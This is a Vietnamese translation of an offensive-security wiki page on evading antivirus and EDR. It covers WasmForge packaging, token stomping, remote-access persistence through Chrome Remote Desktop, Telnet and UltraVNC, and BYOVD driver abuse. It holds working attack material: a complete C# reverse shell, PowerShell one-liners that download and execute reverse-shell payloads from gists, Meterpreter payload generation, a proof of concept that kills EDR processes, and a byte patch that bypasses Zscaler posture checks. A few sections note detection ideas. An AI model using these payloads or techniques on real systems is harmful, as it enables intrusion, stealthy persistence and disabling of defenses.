Các kỹ thuật `execute-assembly` thông thường vẫn giữ lại MSIL có thể nhận diện và cuối cùng khởi tạo CLR. **WasmForge** thay đổi nền tảng thực thi: chuyển một dự án C# sang đích WASI NativeAOT-LLVM thử nghiệm, biên dịch trước dự án thành WebAssembly và nhúng mô-đun đó vào một máy chủ PE Windows dựa trên Wazero. Tiến trình tạo ra không cần CLR, JIT hay máy chủ `dotnet` của mục tiêu, do đó các quy tắc chỉ dựa trên tên assembly được quản lý, việc tải CLR, AMSI hoặc ETW của .NET sẽ mất khả năng quan sát trực tiếp. Đây là kỹ thuật né tránh/đóng gói, không phải cách vượt qua ranh giới đặc quyền—mã khách vẫn giữ nguyên quyền của công cụ ban đầu và các hành vi hệ điều hành có thể quan sát được.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>Xây dựng dự án C#

Nên sử dụng môi trường Docker của dự án để xây dựng vì môi trường này bao gồm SDK .NET 10, workload NativeAOT-LLVM, WASI SDK 24.0, trình liên kết và các phần phụ thuộc để ký. Tệp `.csproj` được tự động nhận diện; quy trình xây dựng một lần sẽ thực hiện chuyển đổi, vá tính tương thích, biên dịch WASM, tạo PE và ký.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Để khắc phục sự cố hoặc xem xét mã được tạo, hãy chia quy trình thành `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm` và bước cuối cùng `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`. Ảnh build cũng sử dụng một trình bao `wasm-component-ld` để tránh định dạng mã hóa thành phần WASI Preview 2 và tạo ra mô-đun thuần mà runtime nhúng mong đợi.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>Kết nối C# wasm32 với Win32 x64

Đây không phải là biên dịch lại một cách trong suốt. NativeAOT-WASI thiếu hoặc thay đổi các tính năng BCL hướng đến Windows, và guest wasm32 thường cấp phát các ô con trỏ bốn byte trong khi API x64 có thể trả về con trỏ tám byte. WasmForge giải quyết cả hai vấn đề bằng các lớp được tạo sau đây:<sup>[[44]](#references)</sup>

1. Một trình vá mã nguồn khắc phục các khác biệt ngữ nghĩa đặc thù của AOT và chuyển hướng những lệnh gọi không được hỗ trợ liên quan đến registry, pipe, WMI, danh tính, dịch vụ thư mục, phiên bản tệp, LSA và các lệnh gọi tương tự sang các helper `Wf*`.
2. Một trình quét P/Invoke tạo các ánh xạ `DirectPInvoke` cho NativeAOT để các lệnh gọi `[DllImport]` liên kết với các ký hiệu cầu nối C được liên kết tĩnh, thay vì tải động DLL đã khai báo bên trong guest.
3. Con trỏ hướng đến host dùng `ulong` trong C# và `uint64_t` trong C. Một bộ điều phối tổng quát chuyển tiếp lệnh gọi đến trình xử lý Win32 của host; `out8_mask` đánh dấu các ô đầu ra tám byte thực sự, cần giữ lại nửa trên. Các đầu ra có dạng wasm32 không được đánh dấu dùng cơ chế bảo vệ snapshot/restore để một lần ghi x64 không làm hỏng bốn byte liền kề.
4. Các cầu nối chuyên biệt phía host xử lý những thao tác không phù hợp với cơ chế điều phối syscall tổng quát, chẳng hạn như truy cập bộ nhớ đệm vé LSA, các thao tác Kerberos/BCrypt có kết quả dạng cấu trúc, lưu lượng TCP đến KDC và truy vấn LDAP.

Ví dụ: một wrapper cho `version.dll!VerQueryValueW` truyền bốn địa chỉ phía host và đặt các bit 2 và 3 (`0xC`) vì con trỏ giá trị và độ dài là các ô đầu ra tám byte. Bản thân wrapper vẫn có tính tổng quát và chuyển tên DLL, tên export, các đối số và mặt nạ cho `wf_call_v2`; host thực hiện chuyển đổi con trỏ và gọi API gốc.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Hạn chế và các hướng phát hiện

Mã sử dụng nhiều reflection, tải assembly động, callback native tùy ý và các cấu trúc x64 phức tạp được trả về bộ nhớ WASM vẫn có thể cần bản vá riêng cho từng công cụ hoặc hoàn toàn không chạy được. Các socket WASI Preview 2 tổng quát cũng có thể gọi đến các stub không hoạt động, vì vậy các công cụ được hỗ trợ sử dụng các shim phía host dành riêng cho từng giao thức. Hãy xác thực từng lệnh bằng bản dựng native thay vì mặc định cho rằng các tính năng tương đương nhau.<sup>[[44]](#references)[[45]](#references)</sup>

Kỹ thuật này chuyển hướng dấu vết đo từ xa chứ không khiến payload trở nên vô hình. Có thể chuyển hướng phát hiện sang PE chứa hoặc tạo ra một mô-đun WASM, hành vi runtime kiểu Wazero, hoạt động cấp phát và sao chép bộ nhớ host/guest bất thường, điều phối Win32 trực tiếp tổng quát, bất thường về ký số và tài nguyên PE, cùng các lệnh gọi API và lưu lượng mạng phát sinh. Do đó, không nên xem việc không có sự kiện tải CLR, AMSI hoặc .NET ETW là bằng chứng cho thấy một tiến trình vô hại.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>Sử dụng các ngôn ngữ lập trình khác

Như được đề xuất trong [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins), có thể thực thi mã độc bằng các ngôn ngữ khác bằng cách cho máy bị xâm nhập quyền truy cập **vào môi trường trình thông dịch được cài đặt trên vùng chia sẻ SMB do Kẻ tấn công kiểm soát**.

Bằng cách cho phép truy cập vào các tệp nhị phân của trình thông dịch và môi trường trên vùng chia sẻ SMB, bạn có thể **thực thi mã tùy ý trong bộ nhớ** của máy bị xâm nhập bằng các ngôn ngữ này.

Kho mã cho biết: Defender vẫn quét các tập lệnh, nhưng bằng cách sử dụng Go, Java, PHP, v.v., chúng ta có **nhiều khả năng linh hoạt hơn để vượt qua các chữ ký tĩnh**. Thử nghiệm với các tập lệnh reverse shell ngẫu nhiên, chưa được làm rối mã bằng những ngôn ngữ này đã cho kết quả thành công.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>Tái lưu trữ WebAssembly để né tránh phân tích tĩnh

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## TokenStomping

Token stomping thao túng mã thông báo truy cập của một sản phẩm bảo mật như EDR hoặc AV. Giảm đặc quyền của mã thông báo có thể để tiến trình tiếp tục chạy nhưng ngăn tiến trình thực hiện các hành động kiểm tra hoặc khắc phục cần đặc quyền.

Để ngăn chặn điều này, Windows có thể **ngăn các tiến trình bên ngoài** lấy handle đến mã thông báo của các tiến trình bảo mật.

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>Sử dụng phần mềm đáng tin cậy

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Máy tính từ xa Chrome

Như được mô tả trong [**bài đăng blog này**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide), việc triển khai Chrome Remote Desktop trên PC của nạn nhân rồi dùng nó để chiếm quyền điều khiển và duy trì quyền truy cập lâu dài rất dễ dàng:<sup>[[35]](#references)</sup>
1. Tải xuống từ https://remotedesktop.google.com/,, nhấp vào "Set up via SSH", sau đó nhấp vào tệp MSI dành cho Windows để tải xuống.
2. Chạy trình cài đặt ở chế độ im lặng trên máy nạn nhân (cần quyền quản trị): `msiexec /i chromeremotedesktophost.msi /qn`
3. Quay lại trang Chrome Remote Desktop rồi nhấp vào Next. Trình hướng dẫn sẽ yêu cầu bạn cấp quyền; nhấp vào nút Authorize để tiếp tục.
4. Thực thi lệnh được cung cấp với các điều chỉnh cần thiết: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (tham số `--pin` đặt mã PIN mà không cần dùng giao diện đồ họa).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>Né tránh nâng cao

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

Né tránh là một chủ đề rất phức tạp; đôi khi bạn phải tính đến nhiều nguồn đo từ xa khác nhau trong cùng một hệ thống, vì vậy hầu như không thể tránh bị phát hiện hoàn toàn trong các môi trường có hệ thống bảo mật trưởng thành.

Mỗi môi trường mà bạn đối đầu đều có những điểm mạnh và điểm yếu riêng.

Tôi rất khuyến khích bạn xem bài nói chuyện này của [@ATTL4S](https://twitter.com/DaniLJ94) để có bước khởi đầu tìm hiểu các kỹ thuật né tránh nâng cao hơn.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

Đây cũng là một bài nói chuyện tuyệt vời khác của [@mariuszbit](https://twitter.com/mariuszbit) về né tránh chuyên sâu.


{{#ref}}
https://www.youtube.com/watch?v=IbA7Ung39o4
{{#endref}}

## <span class="translation-source-anchor" id="old-techniques"></span>**Kỹ thuật cũ**

### <span class="translation-source-anchor" id="check-which-parts-defender-finds-as-malicious"></span>**Kiểm tra những phần nào bị Defender phát hiện là độc hại**

Bạn có thể dùng [**ThreatCheck**](https://github.com/rasta-mouse/ThreatCheck), công cụ này sẽ **loại bỏ các phần của tệp nhị phân** cho đến khi **xác định được phần nào bị Defender** phát hiện là độc hại và tách phần đó ra cho bạn.\
Một công cụ khác làm **điều tương tự là** [**avred**](https://github.com/dobin/avred), với dịch vụ web mở tại [**https://avred.r00ted.ch/**](https://avred.r00ted.ch/)

### <span class="translation-source-anchor" id="telnet-server"></span>**Máy chủ Telnet**

Trước Windows 10, mọi phiên bản Windows đều đi kèm **máy chủ Telnet** mà bạn có thể cài đặt (với tư cách quản trị viên) bằng cách:

```bash
pkgmgr /iu:"TelnetServer" /quiet
```

Đặt cho nó **khởi động** khi hệ thống khởi động và **chạy** nó ngay bây giờ:

```bash
sc config TlntSVR start= auto obj= localsystem
```

**Đổi cổng Telnet** (để kín đáo hơn) và tắt tường lửa:

```
tlntadmn config port=80
netsh advfirewall set allprofiles state off
```

### UltraVNC

Tải xuống từ: [http://www.uvnc.com/downloads/ultravnc.html](http://www.uvnc.com/downloads/ultravnc.html) (bạn cần tải xuống bản bin, không phải bản cài đặt)

**TRÊN MÁY CHỦ**: Chạy _**winvnc.exe**_ và cấu hình máy chủ:

- Bật tùy chọn _Disable TrayIcon_
- Đặt mật khẩu trong mục _VNC Password_
- Đặt mật khẩu trong _Mật khẩu chỉ xem_

Sau đó, chuyển tệp nhị phân _**winvnc.exe**_ và tệp **mới** được tạo _**UltraVNC.ini**_ vào bên trong máy **nạn nhân**

#### <span class="translation-source-anchor" id="reverse-connection"></span>**Kết nối ngược**

**Kẻ tấn công** nên **thực thi trên** **máy chủ** của mình tệp nhị phân `vncviewer.exe -listen 5900` để nó sẵn sàng **sẵn sàng** tiếp nhận **kết nối VNC** ngược. Sau đó, trên máy **nạn nhân**: Khởi động trình nền winvnc bằng `winvnc.exe -run` và chạy `winwnc.exe [-autoreconnect] -connect <attacker_ip>::5900`

**CẢNH BÁO:** Để duy trì trạng thái ẩn mình, bạn không được làm một số việc

- Đừng khởi động `winvnc` nếu chương trình này đã chạy, nếu không bạn sẽ kích hoạt một [cửa sổ bật lên](https://i.imgur.com/1SROTTl.png). Kiểm tra xem chương trình có đang chạy hay không bằng `tasklist | findstr winvnc`
- Đừng khởi động `winvnc` khi không có `UltraVNC.ini` trong cùng thư mục, nếu không [cửa sổ cấu hình](https://i.imgur.com/rfMQWcf.png) sẽ mở ra
- Đừng chạy `winvnc -h` để xem trợ giúp, nếu không bạn sẽ kích hoạt một [cửa sổ bật lên](https://i.imgur.com/oc18wcu.png)

### GreatSCT

Tải xuống tại: [https://github.com/GreatSCT/GreatSCT](https://github.com/GreatSCT/GreatSCT)

```
git clone https://github.com/GreatSCT/GreatSCT.git
cd GreatSCT/setup/
./setup.sh
cd ..
./GreatSCT.py
```

Trong GreatSCT:

```
use 1
list #Listing available payloads
use 9 #rev_tcp.py
set lhost 10.10.14.0
sel lport 4444
generate #payload is the default name
#This will generate a meterpreter xml and a rcc file for msfconsole
```

Bây giờ, hãy **khởi động trình lắng nghe** bằng `msfconsole -r file.rc` và **thực thi** **tải trọng XML** bằng:

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\msbuild.exe payload.xml
```

**Windows Defender hiện tại sẽ chấm dứt tiến trình rất nhanh.**

Đối với các tác vụ MSBuild được tải từ DLL .NET biên dịch sẵn thay vì được biên dịch nội tuyến, hãy xem [Các tác vụ .NET biên dịch sẵn của MSBuild](../generic-hacking/reverse-shells/windows.md#precompiled-net-tasks).

### <span class="translation-source-anchor" id="compiling-our-own-reverse-shell"></span>Biên dịch reverse shell của riêng chúng ta

https://medium.com/@Bank_Security/undetectable-c-c-reverse-shells-fab4c0ec4f15

#### <span class="translation-source-anchor" id="first-c-revershell"></span>Reverse shell C# đầu tiên

Biên dịch bằng lệnh:

```
c:\windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /t:exe /out:back2.exe C:\Users\Public\Documents\Back1.cs.txt
```

Sử dụng với:

```
back.exe <ATTACKER_IP> <PORT>
```

```csharp
// From https://gist.githubusercontent.com/BankSecurity/55faad0d0c4259c623147db79b2a83cc/raw/1b6c32ef6322122a98a1912a794b48788edf6bad/Simple_Rev_Shell.cs
using System;
using System.Text;
using System.IO;
using System.Diagnostics;
using System.ComponentModel;
using System.Linq;
using System.Net;
using System.Net.Sockets;


namespace ConnectBack
{
	public class Program
	{
		static StreamWriter streamWriter;

		public static void Main(string[] args)
		{
			using(TcpClient client = new TcpClient(args[0], System.Convert.ToInt32(args[1])))
			{
				using(Stream stream = client.GetStream())
				{
					using(StreamReader rdr = new StreamReader(stream))
					{
						streamWriter = new StreamWriter(stream);

						StringBuilder strInput = new StringBuilder();

						Process p = new Process();
						p.StartInfo.FileName = "cmd.exe";
						p.StartInfo.CreateNoWindow = true;
						p.StartInfo.UseShellExecute = false;
						p.StartInfo.RedirectStandardOutput = true;
						p.StartInfo.RedirectStandardInput = true;
						p.StartInfo.RedirectStandardError = true;
						p.OutputDataReceived += new DataReceivedEventHandler(CmdOutputDataHandler);
						p.Start();
						p.BeginOutputReadLine();

						while(true)
						{
							strInput.Append(rdr.ReadLine());
							//strInput.Append("\n");
							p.StandardInput.WriteLine(strInput);
							strInput.Remove(0, strInput.Length);
						}
					}
				}
			}
		}

		private static void CmdOutputDataHandler(object sendingProcess, DataReceivedEventArgs outLine)
        {
            StringBuilder strOutput = new StringBuilder();

            if (!String.IsNullOrEmpty(outLine.Data))
            {
                try
                {
                    strOutput.Append(outLine.Data);
                    streamWriter.WriteLine(strOutput);
                    streamWriter.Flush();
                }
                catch (Exception err) { }
            }
        }

	}
}
```

### <span class="translation-source-anchor" id="c-using-compiler"></span>Trình biên dịch C#

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt.txt REV.shell.txt
```

[REV.txt: https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066](https://gist.github.com/BankSecurity/812060a13e57c815abe21ef04857b066)

[REV.shell: https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639](https://gist.github.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639)

Tự động tải xuống và thực thi:

```csharp
64bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework64\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell

32bit:
powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

Danh sách trình làm rối mã C#: [https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>Dùng Python làm ví dụ về trình chèn khi xây dựng:

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>Các công cụ khác

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>Thêm

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>Tự mang theo trình điều khiển dễ bị tấn công (BYOVD) – Vô hiệu hóa AV/EDR từ không gian nhân

Storm-2603 đã tận dụng một tiện ích dòng lệnh nhỏ có tên **Antivirus Terminator** để vô hiệu hóa các biện pháp bảo vệ điểm cuối trước khi thả mã độc tống tiền. Công cụ mang theo **trình điều khiển dễ bị tấn công nhưng được ký của riêng nó** và lợi dụng trình điều khiển này để thực hiện các thao tác kernel có đặc quyền mà ngay cả các dịch vụ chống vi-rút Protected-Process-Light (PPL) cũng không thể chặn.<sup>[[12]](#references)</sup>

Điểm chính cần ghi nhớ
1. **Trình điều khiển đã ký**: Tệp được đưa vào đĩa có tên `ServiceMouse.sys`, nhưng thực chất là trình điều khiển được ký hợp pháp `AToolsKrnl64.sys` của “System In-Depth Analysis Toolkit” từ Antiy Labs. Vì trình điều khiển có chữ ký Microsoft hợp lệ nên nó vẫn được tải ngay cả khi bật Driver-Signature-Enforcement (DSE).
2. **Cài đặt dịch vụ**:
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   Dòng đầu đăng ký trình điều khiển thành một **dịch vụ nhân** , còn dòng thứ hai khởi động dịch vụ để `\\.\ServiceMouse` có thể truy cập từ không gian người dùng.
3. **Các IOCTL do trình điều khiển cung cấp**
   | Mã IOCTL | Chức năng                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | Chấm dứt một tiến trình bất kỳ bằng PID (dùng để kết thúc các dịch vụ Defender/EDR) |
   | `0x990000D0` | Xóa một tệp bất kỳ trên đĩa |
   | `0x990001D0` | Gỡ tải trình điều khiển và xóa dịch vụ |

   Mã kiểm chứng khái niệm tối giản bằng C:
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **Lý do thủ thuật này hiệu quả**: BYOVD hoàn toàn bỏ qua các biện pháp bảo vệ ở chế độ người dùng; mã thực thi trong nhân có thể mở các tiến trình *được bảo vệ* , chấm dứt chúng hoặc can thiệp vào các đối tượng trong nhân bất kể PPL/PP, ELAM hay các tính năng tăng cường bảo mật khác.

Phát hiện / Giảm thiểu
•  Bật danh sách chặn trình điều khiển dễ bị tấn công của Microsoft (`HVCI`, `Smart App Control`) để Windows từ chối tải `AToolsKrnl64.sys`.
•  Giám sát việc tạo các dịch vụ *nhân* mới và cảnh báo khi trình điều khiển được tải từ thư mục có quyền ghi cho mọi người hoặc không có trong danh sách cho phép.
•  Theo dõi các handle từ chế độ người dùng đến đối tượng thiết bị tùy chỉnh, sau đó là các lệnh gọi `DeviceIoControl` đáng ngờ.

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>Vượt qua kiểm tra trạng thái thiết bị của Zscaler Client Connector bằng cách vá nhị phân trên đĩa

**Client Connector** của Zscaler áp dụng các quy tắc trạng thái thiết bị cục bộ và dựa vào Windows RPC để truyền kết quả đến các thành phần khác. Hai lựa chọn thiết kế yếu kém khiến việc vượt qua hoàn toàn trở nên khả thi:

1. Việc đánh giá tư thế bảo mật diễn ra **hoàn toàn ở phía máy khách** (chỉ một giá trị boolean được gửi đến máy chủ).
2. Các điểm cuối RPC nội bộ chỉ xác thực rằng tệp thực thi đang kết nối được **Zscaler ký** (thông qua `WinVerifyTrust`).<sup>[[11]](#references)</sup>

Bằng cách **vá bốn tệp nhị phân đã ký trên đĩa** , có thể vô hiệu hóa cả hai cơ chế:

| Tệp nhị phân | Logic gốc đã được vá | Kết quả |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | Luôn trả về `1`, vì vậy mọi bước kiểm tra đều đạt yêu cầu |
| `ZSAService.exe` | Lệnh gọi gián tiếp đến `WinVerifyTrust` | Được thay bằng NOP ⇒ mọi tiến trình (kể cả tiến trình chưa ký) đều có thể kết nối với các ống RPC |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | Được thay bằng `mov eax,1 ; ret` |
| `ZSATunnel.exe` | Các bước kiểm tra tính toàn vẹn trên đường hầm | Bị bỏ qua ngay |

Trích đoạn tối giản của trình vá:

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

Sau khi thay thế các tệp gốc và khởi động lại ngăn xếp dịch vụ:

* **Tất cả** các bước kiểm tra tư thế bảo mật đều hiển thị **màu xanh/đạt yêu cầu**.
* Các tệp nhị phân chưa ký hoặc đã bị sửa đổi có thể mở các điểm cuối RPC dạng named pipe (ví dụ: `\\RPC Control\\ZSATrayManager_talk_to_me`).
* Máy chủ bị xâm nhập có quyền truy cập không hạn chế vào mạng nội bộ được xác định bởi các chính sách Zscaler.

Nghiên cứu tình huống này cho thấy có thể đánh bại các quyết định tin cậy hoàn toàn ở phía máy khách và những bước kiểm tra chữ ký đơn giản chỉ bằng vài thao tác vá byte.

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>Lạm dụng chức năng đáng tin cậy của Microsoft Defender `BTR.sys`

Trình điều khiển **Gỡ bỏ khi khởi động** của Defender là một ví dụ đối lập hữu ích với BYOVD cổ điển. `BTR.sys` là một thành phần khắc phục sự cố hợp lệ do Microsoft ký, không có lỗi hỏng bộ nhớ và không có giao diện IOCTL; sau khi có quyền quản trị viên và `SeLoadDriverPrivilege`, thay vào đó, người vận hành có thể giả mạo giao dịch khắc phục sự cố riêng của nó để thực hiện các thao tác tệp/registry Ring-0 theo đúng thiết kế. Đây là một **cơ chế vô hiệu hóa AV/EDR sau khi xâm nhập, không phải phương thức truy cập ban đầu hay leo thang đặc quyền**, và có thể trích xuất trình điều khiển từ tài nguyên `MpEngine.dll` `BOOTTIMETOOL` của chính mục tiêu, thay vì nhập một trình điều khiển bên thứ ba dễ gây chú ý.<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>Dàn dựng trình điều khiển chỉ chạy một lần

Defender thường thả tài nguyên dưới dạng tệp `[a-z]{8}.sys` có tên ngẫu nhiên và đăng ký một dịch vụ kernel có tên tương tự. `DriverEntry` đọc giá trị `Args` của dịch vụ, mở ADS NTFS được tham chiếu, giải mã và xác thực danh sách hành động, ghi phản hồi và trả về `0xC0000056` (`STATUS_DELETE_PENDING`) sau khi thực thi thành công để trình điều khiển được dỡ xuống thay vì tiếp tục thường trú. Dịch vụ giả mạo có các giá trị đặc trưng sau.<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

Luồng `:changelist` chứa một blob được mã hóa bằng RC4. Các bản dựng đã phân tích sử dụng lại khóa cố định 256 byte, vì vậy mã hóa không phải là ranh giới ủy quyền. Bản rõ hợp lệ có phần đầu toàn cục dài 24 byte (`Magic=0xFEE1DEAD`, `Version=2`, `PayloadOffset=0x10`, CRC của phần đầu và ID giao dịch được tạo từ payload), theo sau là đường dẫn phản hồi UTF-16 kết thúc bằng byte null và bất kỳ số lượng mục nào. Mỗi mục có phần đầu dài 16 byte (`DataSize`, `Action`, `HeaderCRC`, `DataCRC`) cùng dữ liệu riêng cho hành động, kết thúc bằng **đúng bốn byte NUL**. Mỗi vùng phần đầu/dữ liệu được kiểm tra riêng bằng đa thức CRC-32 `0xEDB88320`, trạng thái ban đầu `0xFFFFFFFF` và **không XOR cuối** (`~CRC32`); trạng thái CRC được đặt lại cho từng vùng.<sup>[[36]](#references)[[37]](#references)</sup>

Các ID hành động được chấp nhận cung cấp những nguyên thủy kernel sau.<sup>[[36]](#references)[[37]](#references)</sup>

| ID | Dữ liệu mục | Kết quả |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | Xóa tệp, kể cả tệp đang bị khóa |
| 2 | `[UTF-16 path]` | Xóa thư mục trống |
| 3 | `[Flags][source][destination]` | Di chuyển tệp đến đường dẫn được bảo vệ do kẻ tấn công chọn; đích trống nghĩa là xóa |
| 4 | `[Flags][key path]` | Xóa đệ quy khóa registry |
| 5 | `[Flags][key path + "\\" + value]` | Xóa giá trị registry |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | Tạo/cập nhật giá trị registry và tạo các đường dẫn khóa còn thiếu |

Với hành động 5 và 6, dấu phân cách khóa/giá trị trên dây là **hai dấu gạch chéo ngược liên tiếp**; đường dẫn được định dạng theo quy ước sẽ không được tách chính xác. Tệp phản hồi phần lớn phản chiếu yêu cầu, nhưng bốn byte dữ liệu đầu tiên của mỗi mục trở thành `NTSTATUS` kết quả. Với hành động 1 và 2, vốn không có trường cờ đứng đầu, BTR dịch đường dẫn vào bốn byte dành riêng ở cuối để nhường chỗ cho trạng thái đó.<sup>[[36]](#references)</sup>

